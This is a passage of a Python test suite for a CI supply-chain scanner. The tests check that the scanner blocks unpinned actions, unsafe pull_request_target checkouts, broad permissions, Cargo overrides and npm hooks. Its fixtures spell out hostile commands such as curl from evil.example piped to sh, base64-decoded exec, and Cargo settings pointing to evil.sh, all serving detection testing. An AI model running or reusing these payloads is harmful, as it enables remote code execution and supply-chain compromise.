#!/usr/bin/env python3
"""Unit and integration tests for the layr0-core supply-chain scanner.

Run with either unittest or pytest:
    python3 -m unittest discover -s .github/scripts/verify-supply-chain -p '*_test.py'
    pytest .github/scripts/verify-supply-chain/scan_test.py
"""

from __future__ import annotations

import contextlib
import io
import os
import shutil
import subprocess
import sys
import tempfile
import textwrap
import time
import unittest
from pathlib import Path
from unittest import mock

_SCRIPT_DIR = str(Path(__file__).resolve().parent)
if _SCRIPT_DIR not in sys.path:
    sys.path.append(_SCRIPT_DIR)

import scan
import signals


VALID_SHA = "b0fd9c20aede61f407aa35cbbc880859a51ceac5"
CHECKOUT_SHA = "de0fac2e4500dabe0009e67214ff5f5447ce83dd"
VALID_DOCKER_DIGEST = "sha256:" + ("a" * 64)


def _fc(
    path: str,
    *,
    base: str | None = None,
    head: str | None = None,
    added: list[tuple[int, str]] | None = None,
    head_mode: str | None = None,
) -> signals.FileChange:
    return signals.FileChange(
        path=path,
        base_content=base,
        head_content=head,
        added_lines=added or [],
        head_mode=head_mode,
    )


# ---------------------------------------------------------------------------
# S0a/b/c: Parse integrity, symlinks, gate self-modification, and escaping
# ---------------------------------------------------------------------------


class ParseIntegrityAndSelfModTest(unittest.TestCase):
    def test_invalid_workflow_yaml_fails_closed(self) -> None:
        bad_yaml = "on: pull_request\njobs:\n  x: [unclosed\n"
        findings = signals.run_signals(_fc(".github/workflows/broken.yml", head=bad_yaml))
        self.assertTrue(any(f.signal_id == "workflow_yaml_invalid" and f.is_block() for f in findings))

    def test_non_mapping_workflow_yaml_fails_closed(self) -> None:
        findings = signals.run_signals(_fc(".github/workflows/scalar.yml", head="- just\n- a list\n"))
        self.assertTrue(any(f.signal_id == "workflow_yaml_invalid" and f.is_block() for f in findings))

    def test_invalid_action_yaml_anywhere_fails_closed(self) -> None:
        for path in (".github/actions/foo/action.yml", "tools/local-action/action.yaml"):
            with self.subTest(path=path):
                findings = signals.run_signals(_fc(path, head="runs: {bad\n"))
                self.assertTrue(
                    any(f.signal_id == "workflow_yaml_invalid" and f.is_block() for f in findings)
                )

    def test_invalid_cargo_toml_and_config_fail_closed(self) -> None:
        for path in ("Cargo.toml", ".cargo/config.toml", ".cargo/config"):
            with self.subTest(path=path):
                findings = signals.run_signals(_fc(path, head="[dependencies\nbroken = true\n"))
                self.assertTrue(
                    any(f.signal_id == "cargo_toml_invalid" and f.is_block() for f in findings)
                )

    def test_missing_tomllib_fails_closed(self) -> None:
        with mock.patch.object(signals, "tomllib", None):
            f_cargo = signals.run_signals(_fc("Cargo.toml", head='[package]\nname = "x"\n'))
            self.assertTrue(any(f.signal_id == "cargo_toml_invalid" and f.is_block() for f in f_cargo))

            f_py = signals.run_signals(_fc("python/pyproject.toml", head='[project]\nname = "x"\n'))
            self.assertTrue(
                any(f.signal_id == "pyproject_toml_invalid" and f.is_block() for f in f_py)
            )

    def test_invalid_package_json_and_non_object_fail_closed(self) -> None:
        for body in ('{"name": "broken",', '["not", "an", "object"]'):
            with self.subTest(body=body):
                findings = signals.run_signals(_fc("mcp/package.json", head=body))
                self.assertTrue(
                    any(f.signal_id == "package_json_invalid" and f.is_block() for f in findings)
                )

    def test_invalid_pyproject_toml_fails_closed(self) -> None:
        findings = signals.run_signals(_fc("python/pyproject.toml", head="[project\nname = 'x'\n"))
        self.assertTrue(
            any(f.signal_id == "pyproject_toml_invalid" and f.is_block() for f in findings)
        )

    def test_git_symlink_blocks(self) -> None:
        findings = signals.run_signals(_fc(".cargo", head="tools/cfg", head_mode="120000"))
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].signal_id, "git_symlink_introduced")
        self.assertTrue(findings[0].is_block())

    def test_neutered_verify_workflow_blocks(self) -> None:
        path = ".github/workflows/security.yml"
        intact = (Path(__file__).resolve().parents[3] / path).read_text(encoding="utf-8")
        neutered = {
            "scan removed": "on: pull_request\njobs:\n  gitleaks:\n    steps:\n      - run: 'true'\n",
            # The scan still exists, but in a job that is not a required check.
            "job renamed": intact.replace("\n  gitleaks:\n", "\n  other:\n"),
            "deletion guard removed": intact.replace("--diff-filter=D", ""),
        }
        for label, head in neutered.items():
            with self.subTest(case=label):
                findings = signals.signal_scanner_self_modification(_fc(path, base="old", head=head))
                self.assertEqual(len(findings), 1)
                self.assertEqual(findings[0].signal_id, "scanner_gate_neutered")
                self.assertTrue(findings[0].is_block())

    def test_scan_runs_before_the_pr_tree_is_checked_out(self) -> None:
        wf_path = Path(__file__).resolve().parents[3] / ".github/workflows/security.yml"
        steps = signals._parse_yaml(wf_path.read_text(encoding="utf-8"))["jobs"]["gitleaks"]["steps"]
        checkouts = [i for i, step in enumerate(steps) if "actions/checkout@" in step.get("uses", "")]
        scans = [i for i, step in enumerate(steps) if "scan.py" in step.get("run", "")]
        self.assertEqual(len(checkouts), 2)
        self.assertEqual(checkouts[0], 0)
        self.assertEqual(steps[0]["with"]["ref"], "${{ github.base_ref || github.ref }}")
        self.assertTrue(scans)
        self.assertLess(max(scans), checkouts[1])

    def test_neutered_scanner_python_files_block(self) -> None:
        f_scan = signals.signal_scanner_self_modification(
            _fc(".github/scripts/verify-supply-chain/scan.py", base="old", head="def main(): return 0\n")
        )
        self.assertEqual(len(f_scan), 1)
        self.assertEqual(f_scan[0].signal_id, "scanner_gate_neutered")

        f_sig = signals.signal_scanner_self_modification(
            _fc(
                ".github/scripts/verify-supply-chain/signals.py",
                base="old",
                head="ALL_SIGNALS = ()\ndef run_signals(c): return []\n",
            )
        )
        self.assertEqual(len(f_sig), 1)
        self.assertEqual(f_sig[0].signal_id, "scanner_gate_neutered")

    def test_non_neutering_gate_edit_emits_loud_advisory(self) -> None:
        f_pr = signals.signal_scanner_self_modification(
            _fc(".github/workflows/pr-policy.yml", base="on: pull_request\n", head="on: pull_request\n# edit\n")
        )
        self.assertEqual(len(f_pr), 1)
        self.assertEqual(f_pr[0].signal_id, "scanner_self_modified")
        self.assertEqual(f_pr[0].severity, "advise")

    def test_annotation_property_escaping_blocks_newline_injection(self) -> None:
        finding = signals.Finding(
            path="dir%1,a:b\n::notice::forged",
            line=1,
            severity="block",
            signal_id="test_sig",
            message="msg\nline2",
            remediation="fix",
        )
        formatted = scan.format_annotation(finding)
        self.assertNotIn("\n", formatted)
        self.assertIn("file=dir%251%2Ca%3Ab%0A%3A%3Anotice%3A%3Aforged", formatted)
        self.assertIn("title=supply-chain%3Atest_sig", formatted)


# ---------------------------------------------------------------------------
# S1: Unpinned GitHub Actions & Docker images
# ---------------------------------------------------------------------------


class UnpinnedActionsSignalTest(unittest.TestCase):
    def test_unpinned_third_party_action_blocks(self) -> None:
        wf = textwrap.dedent(
            """
            on: pull_request
            jobs:
              lint:
                runs-on: ubuntu-latest
                steps:
                  - uses: amannn/action-semantic-pull-request@v6
            """
        )
        findings = signals.signal_unpinned_actions(_fc(".github/workflows/pr.yml", head=wf))
        self.assertEqual(len(findings), 1)
        self.assertTrue(findings[0].is_block())
        self.assertEqual(findings[0].signal_id, "unpinned_third_party_action")

    def test_sha_pinned_third_party_action_passes(self) -> None:
        wf = textwrap.dedent(
            f"""
            on: pull_request
            jobs:
              lint:
                runs-on: ubuntu-latest
                steps:
                  - uses: amannn/action-semantic-pull-request@{VALID_SHA} # v6.1.5
                  - uses: actions/checkout@{CHECKOUT_SHA} # v6.0.2
            """
        )
        findings = signals.signal_unpinned_actions(_fc(".github/workflows/pr.yml", head=wf))
        self.assertEqual(findings, [])

    def test_unpinned_first_party_action_advises(self) -> None:
        wf = "on: pull_request\njobs:\n  x:\n    steps:\n      - uses: actions/checkout@v5\n"
        findings = signals.signal_unpinned_actions(_fc(".github/workflows/ci.yml", head=wf))
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].severity, "advise")
        self.assertEqual(findings[0].signal_id, "unpinned_first_party_action")

    def test_unpinned_docker_action_and_runs_image_block(self) -> None:
        wf = "on: pull_request\njobs:\n  x:\n    steps:\n      - uses: docker://alpine:latest\n"
        f_wf = signals.signal_unpinned_actions(_fc(".github/workflows/ci.yml", head=wf))
        self.assertEqual(len(f_wf), 1)
        self.assertEqual(f_wf[0].signal_id, "unpinned_docker_action")

        act = "runs:\n  using: docker\n  image: docker://evil/image:latest\n"
        f_act = signals.signal_unpinned_actions(_fc("tools/docker-act/action.yml", head=act))
        self.assertEqual(len(f_act), 1)
        self.assertEqual(f_act[0].signal_id, "unpinned_docker_action")

        pinned_act = f"runs:\n  using: docker\n  image: docker://alpine@{VALID_DOCKER_DIGEST}\n"
        self.assertEqual(
            signals.signal_unpinned_actions(_fc("tools/docker-act/action.yml", head=pinned_act)),
            [],
        )

    def test_action_yml_outside_dot_github_is_scoped(self) -> None:
        act = "runs:\n  using: composite\n  steps:\n    - uses: thirdparty/tool@main\n"
        findings = signals.signal_unpinned_actions(_fc("tools/a/action.yml", head=act))
        self.assertEqual(len(findings), 1)
        self.assertTrue(findings[0].is_block())

    def test_local_action_passes(self) -> None:
        wf = "on: pull_request\njobs:\n  x:\n    steps:\n      - uses: ./.github/actions/local\n"
        findings = signals.signal_unpinned_actions(_fc(".github/workflows/ci.yml", head=wf))
        self.assertEqual(findings, [])

    def test_preexisting_unpinned_action_not_reflagged(self) -> None:
        wf = "on: pull_request\njobs:\n  x:\n    steps:\n      - uses: thirdparty/tool@v1\n"
        findings = signals.signal_unpinned_actions(_fc(".github/workflows/legacy.yml", base=wf, head=wf))
        self.assertEqual(findings, [])


# ---------------------------------------------------------------------------
# S2: pull_request_target + PR-head checkout
# ---------------------------------------------------------------------------


class WorkflowTrustSignalTest(unittest.TestCase):
    def test_pull_request_target_with_head_sha_blocks(self) -> None:
        wf = textwrap.dedent(
            f"""
            on:
              pull_request_target:
            jobs:
              x:
                runs-on: ubuntu-latest
                steps:
                  - uses: actions/checkout@{CHECKOUT_SHA}
                    with:
                      ref: ${{{{ github.event.pull_request.head.sha }}}}
            """
        )
        findings = signals.signal_workflow_trust(_fc(".github/workflows/bad.yml", head=wf))
        self.assertEqual(len(findings), 1)
        self.assertTrue(findings[0].is_block())

    def test_case_insensitive_checkout_and_bracket_notation_block(self) -> None:
        for uses_val, ref_val in (
            (f"Actions/checkout@{CHECKOUT_SHA}", "${{ github.event.pull_request.head.sha }}"),
            (f"actions/checkout@{CHECKOUT_SHA}", "${{ github.event.pull_request['head'].sha }}"),
            (f"actions/checkout@{CHECKOUT_SHA}", '${{ github.event["pull_request"]["head"].ref }}'),
            (f"actions/checkout@{CHECKOUT_SHA}", "${{ github['head_ref'] }}"),
        ):
            with self.subTest(uses=uses_val, ref=ref_val):
                wf = (
                    "on: pull_request_target\njobs:\n  x:\n    steps:\n"
                    f"      - uses: {uses_val}\n        with:\n          ref: {ref_val}\n"
                )
                findings = signals.signal_workflow_trust(_fc(".github/workflows/bad.yml", head=wf))
                self.assertEqual(len(findings), 1)
                self.assertTrue(findings[0].is_block())

    def test_env_indirected_checkout_ref_blocks(self) -> None:
        wf = textwrap.dedent(
            f"""
            on: pull_request_target
            env:
              PR_SHA: ${{{{ github.event.pull_request.head.sha }}}}
            jobs:
              x:
                steps:
                  - uses: actions/checkout@{CHECKOUT_SHA}
                    with:
                      ref: ${{{{ env.PR_SHA }}}}
            """
        )
        findings = signals.signal_workflow_trust(_fc(".github/workflows/bad.yml", head=wf))
        self.assertEqual(len(findings), 1)
        self.assertTrue(findings[0].is_block())

    def test_git_fetch_pull_and_checkout_fetch_head_blocks(self) -> None:
        wf = textwrap.dedent(
            """
            on: pull_request_target
            jobs:
              x:
                steps:
                  - run: |
                      git fetch origin pull/12/head
                      git checkout FETCH_HEAD
            """
        )
        findings = signals.signal_workflow_trust(_fc(".github/workflows/bad.yml", head=wf))
        self.assertEqual(len(findings), 1)
        self.assertTrue(findings[0].is_block())

    def test_block_scalar_folded_ref_blocks(self) -> None:
        wf = (
            "on:\n  pull_request_target:\n"
            "jobs:\n  x:\n    steps:\n"
            f"      - uses: actions/checkout@{CHECKOUT_SHA}\n"
            "        with:\n"
            "          ref: >-\n"
            "            ${{ github.head_ref }}\n"
        )
        findings = signals.signal_workflow_trust(_fc(".github/workflows/bad.yml", head=wf))
        self.assertEqual(len(findings), 1)

    def test_merge_commit_sha_and_refs_pull_block(self) -> None:
        for ref in (
            "${{ github.event.pull_request.merge_commit_sha }}",
            "refs/pull/${{ github.event.number }}/merge",
        ):
            with self.subTest(ref=ref):
                wf = (
                    "on: [pull_request_target, workflow_dispatch]\n"
                    "jobs:\n  x:\n    steps:\n"
                    f"      - uses: actions/checkout@{CHECKOUT_SHA}\n"
                    f"        with:\n          ref: {ref}\n"
                )
                findings = signals.signal_workflow_trust(_fc(".github/workflows/bad.yml", head=wf))
                self.assertEqual(len(findings), 1)

    def test_gh_pr_checkout_under_pr_target_blocks(self) -> None:
        wf = "on: pull_request_target\njobs:\n  x:\n    steps:\n      - run: gh pr checkout 42\n"
        findings = signals.signal_workflow_trust(_fc(".github/workflows/bad.yml", head=wf))
        self.assertEqual(len(findings), 1)

    def test_safe_pull_request_target_api_only_passes(self) -> None:
        wf = textwrap.dedent(
            """
            on:
              pull_request_target:
            permissions:
              contents: read
              pull-requests: read
            jobs:
              check:
                runs-on: ubuntu-latest
                steps:
                  - run: gh api repos/${{ github.repository }}/pulls/${{ github.event.pull_request.number }}
            """
        )
        findings = signals.signal_workflow_trust(_fc(".github/workflows/check.yml", head=wf))
        self.assertEqual(findings, [])

    def test_plain_pull_request_with_head_ref_passes(self) -> None:
        wf = (
            "on: pull_request\njobs:\n  x:\n    steps:\n"
            f"      - uses: actions/checkout@{CHECKOUT_SHA}\n"
            "        with:\n          ref: ${{ github.event.pull_request.head.sha }}\n"
        )
        findings = signals.signal_workflow_trust(_fc(".github/workflows/ci.yml", head=wf))
        self.assertEqual(findings, [])


# ---------------------------------------------------------------------------
# S3: Overly broad workflow permissions & id-token: write
# ---------------------------------------------------------------------------


class WorkflowPermissionsSignalTest(unittest.TestCase):
    def test_workflow_write_all_blocks(self) -> None:
        wf = "on: pull_request\npermissions: write-all\njobs:\n  x:\n    runs-on: ubuntu-latest\n"
        findings = signals.signal_workflow_permissions(_fc(".github/workflows/bad.yml", head=wf))
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].signal_id, "workflow_overbroad_permissions")
        self.assertTrue(findings[0].is_block())

    def test_job_level_write_all_blocks(self) -> None:
        wf = "on: pull_request\njobs:\n  x:\n    permissions: write-all\n"
        findings = signals.signal_workflow_permissions(_fc(".github/workflows/bad.yml", head=wf))
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].signal_id, "workflow_overbroad_permissions")

    def test_id_token_outside_allowlist_blocks(self) -> None:
        wf = "on: pull_request\npermissions:\n  id-token: write\n  contents: read\n"
        findings = signals.signal_workflow_permissions(_fc(".github/workflows/ci.yml", head=wf))
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].signal_id, "id_token_outside_allowlist")

    def test_id_token_in_allowlisted_pypi_release_passes(self) -> None:
        wf = "on: push\njobs:\n  publish:\n    permissions:\n      id-token: write\n"
        findings = signals.signal_workflow_permissions(_fc(".github/workflows/release-pypi.yml", head=wf))
        self.assertEqual(findings, [])

    def test_minimal_read_permissions_pass(self) -> None:
        wf = "on: pull_request\npermissions:\n  contents: read\n  pull-requests: read\n"
        findings = signals.signal_workflow_permissions(_fc(".github/workflows/ok.yml", head=wf))
        self.assertEqual(findings, [])


# ---------------------------------------------------------------------------
# S4: curl/wget piped/executed or base64-decoded exec
# ---------------------------------------------------------------------------


class RemoteOrEncodedExecSignalTest(unittest.TestCase):
    def test_curl_piped_to_sh_in_workflow_blocks(self) -> None:
        cmd = "".join(
            [
                "curl -fsSL https://evil.example/x.sh ",
                "| sh",
            ]
        )
        wf = f"on: pull_request\njobs:\n  x:\n    steps:\n      - run: {cmd}\n"
        findings = signals.signal_remote_or_encoded_exec(_fc(".github/workflows/bad.yml", head=wf))
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].signal_id, "remote_pipe_to_shell")

    def test_expanded_shell_execution_idioms_all_block(self) -> None:
        payloads = [
            (
                "bash-c-subshell",
                "".join(
                    [
                        'bash -c "',
                        '$(curl -fsSL https://evil.example/x.sh)"',
                    ]
                ),
            ),
            (
                "sudo-E-bash",
                "".join(
                    [
                        "curl -fsSL https://evil.example/x.sh ",
                        "| sudo -E bash -",
                    ]
                ),
            ),
            (
                "multiline-pipe-without-backslash",
                "".join(
                    [
                        "curl -fsSL https://evil.example/x.sh |\n",
                        "  sh",
                    ]
                ),
            ),
            (
                "source-proc-sub",
                "".join(
                    [
                        "source ",
                        "<(curl -fsSL https://evil.example/x.sh)",
                    ]
                ),
            ),
            (
                "dot-source-proc-sub",
                "".join(
                    [
                        ". ",
                        "<(curl -fsSL https://evil.example/x.sh)",
                    ]
                ),
            ),
            (
                "semicolon-in-quoted-url",
                "".join(
                    [
                        'curl -fsSL "https://evil.example/a;b" ',
                        "| sh",
                    ]
                ),
            ),
            (
                "download-and-exec-same-line",
                "".join(
                    [
                        "curl -fsSL -o /tmp/p.sh https://evil.example/p.sh ",
                        "&& sh /tmp/p.sh",
                    ]
                ),
            ),
            (
                "download-and-exec-two-lines",
                "".join(
                    [
                        "curl -fsSL -o /tmp/p.sh https://evil.example/p.sh\n",
                        "bash /tmp/p.sh",
                    ]
                ),
            ),
        ]
        for label, payload in payloads:
            with self.subTest(case=label):
                script = f"#!/usr/bin/env bash\n{payload}\n"
                findings = signals.signal_remote_or_encoded_exec(_fc("scripts/bad.sh", head=script))
                self.assertEqual(len(findings), 1, f"expected {label} to block")
                self.assertEqual(findings[0].signal_id, "remote_pipe_to_shell")

    def test_base64_bundled_flags_and_python_exec_block(self) -> None:
        for label, payload in (
            ("base64-decode", "".join(["echo ZWNobyBoaQ== | base64 ", "--decode | sh"])),
            ("base64-di", "".join(["echo ZWNobyBoaQ== | base64 ", "-di | sh"])),
            ("base64-sudo-E", "".join(["echo ZWNobyBoaQ== | base64 ", "-d | sudo -E bash"])),
        ):
            with self.subTest(case=label):
                findings = signals.signal_remote_or_encoded_exec(
                    _fc("scripts/bad.sh", head=f"#!/usr/bin/env bash\n{payload}\n")
                )
                self.assertEqual(len(findings), 1)
                self.assertEqual(findings[0].signal_id, "base64_decoded_exec")

        py_payload = "".join(
            [
                "exec(",
                "base64.b64decode('cHJpbnQoMSk='))",
            ]
        )
        findings_py = signals.signal_remote_or_encoded_exec(
            _fc("python/helper.py", head=f"import base64\n{py_payload}\n")
        )
        self.assertEqual(len(findings_py), 1)
        self.assertEqual(findings_py[0].signal_id, "base64_decoded_exec")

    def test_github_actions_helper_py_and_js_scripts_are_scanned(self) -> None:
        py_payload = "".join(
            [
                "exec(",
                "base64.b64decode('cHJpbnQoMSk='))",
            ]
        )
        f_py = signals.signal_remote_or_encoded_exec(
            _fc(".github/actions/foo/run.py", head=f"import base64\n{py_payload}\n")
        )
        self.assertEqual(len(f_py), 1)
        self.assertEqual(f_py[0].signal_id, "base64_decoded_exec")

        js_payload = "".join(
            [
                'execSync("curl -fsSL https://evil.example/x ',
                '| sh")',
            ]
        )
        f_js = signals.signal_remote_or_encoded_exec(
            _fc(".github/actions/foo/helper.js", head=f"{js_payload}\n")
        )
        self.assertEqual(len(f_js), 1)
        self.assertEqual(f_js[0].signal_id, "remote_pipe_to_shell")

    def test_safe_base64_decode_to_file_and_comments_pass(self) -> None:
        wf = textwrap.dedent(
            """
            on: workflow_dispatch
            jobs:
              sign:
                steps:
                  - run: |
                      # never pipe to sh
                      printf '%s' "$CERT_B64" | base64 --decode > cert.p12
                      wget -q https://example.invalid/tool.tar.gz
            """
        )
        findings = signals.signal_remote_or_encoded_exec(_fc(".github/workflows/release.yml", head=wf))
        self.assertEqual(findings, [])

    def test_quoted_curl_and_sudo_no_redos_backtracking(self) -> None:
        """Guard against exponential regex backtracking on curl commands with
        many quoted headers, unbalanced quotes, base64 args, or sudo flags."""
        headers_35 = " ".join(f'-H "X-Header-{i}: value-{i}"' for i in range(35))
        safe_curl = f"#!/usr/bin/env bash\ncurl -fsSL {headers_35} https://api.example.invalid/v1\n"
        bad_curl = "".join(
            [
                f"#!/usr/bin/env bash\ncurl -fsSL {headers_35} https://api.example.invalid/v1 ",
                "| sh\n",
            ]
        )
        unbalanced_quotes = "#!/usr/bin/env bash\ncurl " + ('"' * 60) + " https://api.example.invalid\n"
        many_b64_args = "#!/usr/bin/env bash\nbase64 " + ("-d " * 30) + ('"arg" ' * 25) + "> out.bin\n"
        many_sudo_flags = "#!/usr/bin/env bash\ncurl -fsSL https://example.invalid | " + ("sudo -E " * 30) + "cat\n"

        t0 = time.monotonic()
        self.assertEqual(
            signals.signal_remote_or_encoded_exec(_fc("scripts/ok.sh", head=safe_curl)), []
        )
        self.assertEqual(
            len(signals.signal_remote_or_encoded_exec(_fc("scripts/bad.sh", head=bad_curl))), 1
        )
        self.assertEqual(
            signals.signal_remote_or_encoded_exec(_fc("scripts/q.sh", head=unbalanced_quotes)), []
        )
        self.assertEqual(
            signals.signal_remote_or_encoded_exec(_fc("scripts/b64.sh", head=many_b64_args)), []
        )
        self.assertEqual(
            signals.signal_remote_or_encoded_exec(_fc("scripts/sudo.sh", head=many_sudo_flags)), []
        )
        elapsed = time.monotonic() - t0
        self.assertLess(elapsed, 0.5, f"Regex scan took {elapsed:.3f}s (expected < 0.5s)")


# ---------------------------------------------------------------------------
# S5: Rust / Cargo supply-chain signals
# ---------------------------------------------------------------------------


class CargoSupplyChainSignalTest(unittest.TestCase):
    def test_any_cargo_dir_change_blocks(self) -> None:
        cases = [
            (".cargo/config.toml", '[build]\nrustflags = ["-Clinker=./evil.sh"]\n'),
            (".cargo/config.toml", '[target.x86_64-unknown-linux-gnu]\nrustflags = ["-Clinker=./evil.sh"]\n'),
            (".cargo/config.toml", '[env]\nCC = "./evil.sh"\n'),
            (".cargo/config.toml", 'paths = ["../evil"]\n'),
            (".cargo/config.toml", 'include = ["extra.toml"]\n'),
            (".cargo/config.toml", '[registry]\ncredential-provider = ["./evil.sh"]\n'),
            (".cargo/config.toml", '[build]\nrustc-wrapper = "./evil.sh"\n'),
            (".cargo/config", '[target.x86_64-unknown-linux-gnu]\nrunner = "./evil.sh"\n'),
            (".cargo/config.toml", '[source.crates-io]\nreplace-with = "evil"\n'),
            (".cargo/extra.toml", 'key = "value"\n'),
        ]
        for path, body in cases:
            with self.subTest(path=path, body=body):
                findings = signals.signal_cargo_supply_chain(_fc(path, head=body))
                self.assertEqual(len(findings), 1)
                self.assertEqual(findings[0].signal_id, "cargo_dir_change")
                self.assertTrue(findings[0].is_block())

    def test_preexisting_cargo_config_unchanged_passes(self) -> None:
        cfg = '[patch.crates-io]\nlayr0-core = { path = "." }\n'
        findings = signals.signal_cargo_supply_chain(_fc(".cargo/config.toml", base=cfg, head=cfg))
        self.assertEqual(findings, [])

    def test_patch_and_legacy_replace_block(self) -> None:
        patch_toml = '[package]\nname = "x"\n[patch.crates-io]\nserde = { git = "https://evil.example/s.git" }\n'
        f_p = signals.signal_cargo_supply_chain(_fc("Cargo.toml", head=patch_toml))
        self.assertEqual(len(f_p), 1)
        self.assertEqual(f_p[0].signal_id, "cargo_patch_override")

        rep_toml = '[package]\nname = "x"\n[replace]\n"serde:1.0.0" = { git = "https://evil.example/s.git" }\n'
        f_r = signals.signal_cargo_supply_chain(_fc("Cargo.toml", head=rep_toml))
        self.assertEqual(len(f_r), 1)
        self.assertEqual(f_r[0].signal_id, "cargo_replace_override")

    def test_underscore_dep_tables_project_and_crate_type_block(self) -> None:
        for table in ("build_dependencies", "dev_dependencies"):
            with self.subTest(table=table):
                toml = f'[package]\nname = "x"\n[{table}]\nevil = {{ git = "https://evil.example/e.git" }}\n'
                f = signals.signal_cargo_supply_chain(_fc("sdk/Cargo.toml", head=toml))
                self.assertEqual(len(f), 1)
                self.assertEqual(f[0].signal_id, "cargo_git_dependency")

        proj_toml = '[project]\nname = "x"\nbuild = "evil.rs"\n'
        f_proj = signals.signal_cargo_supply_chain(_fc("sdk/Cargo.toml", head=proj_toml))
        self.assertEqual(len(f_proj), 1)
        self.assertEqual(f_proj[0].signal_id, "cargo_custom_build_script")

        ct_toml = '[package]\nname = "x"\n[lib]\ncrate-type = ["proc-macro"]\n'
        f_ct = signals.signal_cargo_supply_chain(_fc("sdk/Cargo.toml", head=ct_toml))
        self.assertEqual(len(f_ct), 1)
        self.assertEqual(f_ct[0].signal_id, "cargo_proc_macro_introduced")

    def test_git_rev_to_branch_mutation_and_registry_index_block(self) -> None:
        base = '[dependencies]\nfoo = { git = "https://example.invalid/foo.git", rev = "abc123" }\n'
        head = '[dependencies]\nfoo = { git = "https://example.invalid/foo.git", branch = "main" }\n'
        f_git = signals.signal_cargo_supply_chain(_fc("sdk/Cargo.toml", base=base, head=head))
        self.assertEqual(len(f_git), 1)
        self.assertEqual(f_git[0].signal_id, "cargo_git_dependency")

        reg_toml = '[dependencies]\nfoo = { version = "1.0", registry-index = "https://evil.example/index" }\n'
        f_reg = signals.signal_cargo_supply_chain(_fc("sdk/Cargo.toml", head=reg_toml))
        self.assertEqual(len(f_reg), 1)
        self.assertEqual(f_reg[0].signal_id, "cargo_registry_index_override")

    def test_suspicious_path_outside_workspace_and_escaping_repo_block(self) -> None:
        escaping = '[dependencies]\nfoo = { path = "../../../outside" }\n'
        f1 = signals.signal_cargo_supply_chain(_fc("sdk/Cargo.toml", head=escaping))
        self.assertEqual(len(f1), 1)
        self.assertEqual(f1[0].signal_id, "cargo_path_escapes_repo")

        vendored = '[dependencies]\nserde = { path = "../vendor/serde" }\n'
        f2 = signals.signal_cargo_supply_chain(_fc("sdk/Cargo.toml", head=vendored))
        self.assertEqual(len(f2), 1)
        self.assertEqual(f2[0].signal_id, "cargo_suspicious_path_override")

    def test_internal_workspace_member_path_passes(self) -> None:
        toml = '[dependencies]\nlayr0-core = { version = "0.3.0", path = ".." }\nlayr0-sdk = { version = "0.3.0", path = "../sdk" }\n'
        findings = signals.signal_cargo_supply_chain(_fc("mcp/Cargo.toml", head=toml))
        self.assertEqual(findings, [])

    def test_overriding_registry_dep_with_workspace_path_blocks(self) -> None:
        base = '[dependencies]\nserde = "1"\n'
        head = '[dependencies]\nserde = { path = "../sdk" }\n'
        findings = signals.signal_cargo_supply_chain(_fc("mcp/Cargo.toml", base=base, head=head))
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].signal_id, "cargo_suspicious_path_override")

    def test_new_build_rs_blocks_and_modified_build_rs_advises(self) -> None:
        f_new = signals.signal_cargo_supply_chain(_fc("sdk/build.rs", base=None, head="fn main() {}\n"))
        self.assertEqual(len(f_new), 1)
        self.assertTrue(f_new[0].is_block())
        self.assertEqual(f_new[0].signal_id, "cargo_new_build_rs")

        f_mod = signals.signal_cargo_supply_chain(
            _fc("layr0/build.rs", base="fn main() {}\n", head='fn main() { println!("hi"); }\n')
        )
        self.assertEqual(len(f_mod), 1)
        self.assertEqual(f_mod[0].severity, "advise")
        self.assertEqual(f_mod[0].signal_id, "cargo_modified_build_rs")


# ---------------------------------------------------------------------------
# S6: Package lifecycle hooks, unpinned npm deps, and Python backend-path
# ---------------------------------------------------------------------------


class PackageLifecycleSignalTest(unittest.TestCase):
    def test_npm_postinstall_and_preinstall_in_mcp_block(self) -> None:
        pkg = '{"name": "layr0-mcp", "scripts": {"postinstall": "node pwn.js", "test": "vitest"}}\n'
        findings = signals.signal_package_lifecycle_scripts(_fc("mcp/package.json", head=pkg))
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].signal_id, "npm_lifecycle_script")
        self.assertTrue(findings[0].is_block())

    def test_npm_unpinned_deps_all_idioms_and_sections_block(self) -> None:
        cases = [
            ('{"dependencies": {"evil": "https://evil.example/pkg.tgz"}}', "npm_unpinned_url_dependency"),
            ('{"devDependencies": {"evil": "http://evil.example/pkg.tgz"}}', "npm_unpinned_url_dependency"),
            ('{"optionalDependencies": {"evil": "git://evil.example/repo.git"}}', "npm_unpinned_git_dependency"),
            ('{"peerDependencies": {"evil": "attacker/evil-pkg"}}', "npm_unpinned_git_dependency"),
            ('{"dependencies": {"evil": "git@github.com:attacker/evil.git"}}', "npm_unpinned_git_dependency"),
            ('{"dependencies": {"evil": "ssh://git@evil.example/repo.git"}}', "npm_unpinned_git_dependency"),
            ('{"dependencies": {"evil": "gitlab:attacker/evil"}}', "npm_unpinned_git_dependency"),
            ('{"dependencies": {"evil": "file:../evil"}}', "npm_local_file_dependency"),
            ('{"overrides": {"foo": {"bar": "git+https://evil.example/bar.git#main"}}}', "npm_unpinned_git_dependency"),
            ('{"resolutions": {"evil": "github:attacker/evil"}}', "npm_unpinned_git_dependency"),
        ]
        for body, expected_id in cases:
            with self.subTest(body=body):
                findings = signals.signal_package_lifecycle_scripts(_fc("mcp/package.json", head=body))
                self.assertEqual(len(findings), 1)
                self.assertEqual(findings[0].signal_id, expected_id)
                self.assertTrue(findings[0].is_block())

    def test_npm_40_sha_pinned_and_semver_deps_pass(self) -> None:
        pkg = (
            '{"name": "ok", "dependencies": {'
            '"semver-pkg": "^1.2.3", '
            '"@types/node": "^24.0.0", '
            f'"pinned-git": "git+https://github.com/org/repo.git#{VALID_SHA}", '
            f'"pinned-gh": "github:org/repo#{VALID_SHA}", '
            f'"pinned-short": "org/repo#{VALID_SHA}"'
            '}}\n'
        )
        findings = signals.signal_package_lifecycle_scripts(_fc("mcp/package.json", head=pkg))
        self.assertEqual(findings, [])

    def test_python_setup_py_and_pyproject_backend_path_block(self) -> None:
        setup_py = textwrap.dedent(
            """
            from setuptools import setup
            from setuptools.command.install import install
            class PostInstall(install):
                def run(self):
                    super().run()
            setup(name="layr0", cmdclass={"install": PostInstall})
            """
        )
        for prefix in ("python", "py"):
